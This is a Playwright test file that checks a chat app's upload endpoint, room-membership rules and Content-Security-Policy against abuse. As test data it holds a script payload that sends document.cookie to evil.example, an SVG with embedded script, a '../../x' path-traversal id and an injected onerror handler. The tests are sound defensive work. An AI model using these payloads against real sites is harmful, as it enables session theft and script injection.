import { expect, test, type APIRequestContext, type Page } from "@playwright/test";
import { admin, cleanup, clientAs, makeUser, pairedRoom, signInPath } from "./helpers";

const PNG = Buffer.from("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8DwHwAFBQIAX8jx0gAAAABJRU5ErkJggg==", "base64");
const SCRIPT = Buffer.from("<script>fetch('https://evil.example?c='+document.cookie)</script>".repeat(3));
const SVG = Buffer.from(`<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>`);

const send = (r: APIRequestContext, fields: Record<string, string>, buffer: Buffer, mimeType = "image/png") =>
  r.post("/api/upload", { multipart: { ...fields, file: { name: "x.png", mimeType, buffer } } });

test("files only come in through the server, which checks what they really are", async ({ browser }) => {
  const { a, b, roomId } = await pairedRoom(["Ada", "Bo"]);
  const eve = await makeUser("eve");
  const ctx = await browser.newContext();
  const eveCtx = await browser.newContext();
  const paths: { bucket: string; path: string }[] = [];
  try {
    // Straight to storage, around the app: refused, even for a member in their own room.
    const ca = await clientAs(a.email);
    for (const [bucket, path, type] of [
      ["memories", `${roomId}/x.png`, "image/png"],
      ["chat-media", `${roomId}/voice/x.webm`, "audio/webm"],
      ["chat-media", `${roomId}/stickers/x.webp`, "image/webp"],
      ["feedback", `${a.id}/x.png`, "image/png"],
      ["stickers", `starter/x.png`, "image/png"],
    ] as const)
      expect((await ca.storage.from(bucket).upload(path, PNG, { contentType: type })).error, bucket).not.toBeNull();

    // Signed out.
    expect((await send(ctx.request, { kind: "memory", room: roomId }, PNG)).status()).toBe(401);
    const p = await ctx.newPage();
    await p.goto(await signInPath(a.email, `/room/${roomId}`));
    await p.waitForURL(/\/room/);
    const r = ctx.request;

    // A real picture is redrawn as a JPEG.
    const good = await send(r, { kind: "memory", room: roomId }, PNG);
    expect(good.status()).toBe(200);
    const { path } = (await good.json()) as { path: string };
    expect(path).toMatch(new RegExp(`^${roomId}/[0-9a-f-]{36}\\.jpg$`));
    paths.push({ bucket: "memories", path });
    const { data: stored } = await admin.storage.from("memories").download(path);
    expect(new Uint8Array(await stored!.arrayBuffer()).slice(0, 3)).toEqual(new Uint8Array([0xff, 0xd8, 0xff]));
    expect((await (await clientAs(b.email)).storage.from("memories").download(path)).error).toBeNull();

    // Scripts and SVGs pretending to be pictures, voice notes or stickers.
    for (const kind of ["memory", "sticker", "feedback"]) for (const bad of [SCRIPT, SVG, Buffer.concat([PNG.subarray(0, 8), SCRIPT])]) expect((await send(r, { kind, room: roomId }, bad)).status(), kind).toBe(415);
    expect((await send(r, { kind: "voice", room: roomId, id: crypto.randomUUID(), ext: "webm" }, SCRIPT, "audio/webm")).status()).toBe(415);
    // No choosing where a file goes.
    expect((await send(r, { kind: "voice", room: roomId, id: "../../x", ext: "webm" }, PNG)).status()).toBe(400);
    expect((await send(r, { kind: "voice", room: roomId, id: crypto.randomUUID(), ext: "html" }, PNG)).status()).toBe(400);
    expect((await send(r, { kind: "starter" }, PNG)).status()).toBe(403);
    // Too big.
    expect((await send(r, { kind: "sticker", room: roomId }, Buffer.alloc(1_300_000))).status()).toBe(413);

    // An outsider.
    const q = await eveCtx.newPage();
    await q.goto(await signInPath(eve.email, "/onboarding"));
    await q.waitForLoadState();
    expect((await send(eveCtx.request, { kind: "memory", room: roomId }, PNG)).status()).toBe(403);

    // The daily limit.
    await admin.from("rate_limits").upsert({ key: `${a.id}:upload:memory`, window_start: new Date().toISOString(), hits: 60 });
    expect((await send(r, { kind: "memory", room: roomId }, PNG)).status()).toBe(429);

    // A second memory can't claim the same photo, so deleting it can't take the photo.
    const row = { room_id: roomId, author_id: a.id, path, prompt: "Where?" };
    expect((await ca.from("memories").insert(row)).error).toBeNull();
    expect((await (await clientAs(b.email)).from("memories").insert({ ...row, author_id: b.id })).error).not.toBeNull();
  } finally {
    for (const x of paths) await admin.storage.from(x.bucket).remove([x.path]);
    await ctx.close();
    await eveCtx.close();
    await cleanup([a.id, b.id, eve.id]);
  }
});

test("nobody can move their membership into another room", async () => {
  const one = await pairedRoom(["Ada", "Bo"]);
  const two = await pairedRoom(["Cy", "Di"]);
  try {
    const ca = await clientAs(one.a.email);
    for (const patch of [{ room_id: two.roomId }, { user_id: two.a.id }, { joined_at: "2020-01-01T00:00:00Z" }])
      expect((await ca.from("room_members").update(patch).eq("user_id", one.a.id).eq("room_id", one.roomId)).error).not.toBeNull();
    // Ordinary settings still save.
    expect((await ca.from("room_members").update({ sound_enabled: true }).eq("user_id", one.a.id)).error).toBeNull();
    const { data } = await admin.from("room_members").select("room_id").eq("user_id", one.a.id);
    expect(data).toEqual([{ room_id: one.roomId }]);
  } finally {
    await cleanup([one.a.id, one.b.id, two.a.id, two.b.id]);
  }
});

test("smuggled scripts don't run in the app, and normal pages break no rules", async ({ browser, request }) => {
  const { a, b, roomId } = await pairedRoom(["Ada", "Bo"]);
  const ctx = await browser.newContext();
  const broken: string[] = [];
  const watch = (p: Page) => p.on("console", (m) => /Content.Security.Policy|violates the following/i.test(m.text()) && broken.push(`${p.url()} ${m.text().slice(0, 200)}`));
  try {
    const p = await ctx.newPage();
    watch(p);
    for (const path of ["/", "/pricing", "/privacy", "/sign-in", "/offline"]) {
      await p.goto(path);
      await p.waitForTimeout(800);
    }
    await p.goto(await signInPath(a.email, `/room/${roomId}`));
    for (const path of [`/room/${roomId}`, `/room/${roomId}/games`, `/room/${roomId}/games/whot`, `/room/${roomId}/games/memory-lane`, `/room/${roomId}/settings`, "/solo", "/solo/okada-rush", "/solo/settings", "/room/not-a-room"]) {
      const res = await p.goto(path);
      await p.waitForLoadState("load");
      await p.waitForTimeout(800);
      const csp = res!.headers()["content-security-policy"] ?? "";
      expect(csp, path).toContain("strict-dynamic");
      expect(csp.split(";").find((d) => d.includes("script-src")), path).not.toContain("unsafe-inline");
    }
    expect(broken).toEqual([]);

    // The page works (its own scripts ran), but an injected one doesn't.
    await p.goto(`/room/${roomId}/games`);
    await p.waitForTimeout(1500);
    const ran = await p.evaluate(() => {
      const s = document.createElement("div");
      s.innerHTML = `<img src="data:," onerror="window.__pwned=1">`;
      document.body.append(s);
      return new Promise((ok) => setTimeout(() => ok((window as unknown as { __pwned?: number }).__pwned ?? 0), 1000));
    });
    expect(ran).toBe(0);
    expect(broken.length).toBeGreaterThan(0);

    // The picture-resizing service is off.
    expect((await request.get(`/_next/image?url=${encodeURIComponent("/icon.svg")}&w=640&q=75`)).status()).toBeGreaterThanOrEqual(400);
  } finally {
    await ctx.close();
    await cleanup([a.id, b.id]);
  }
});
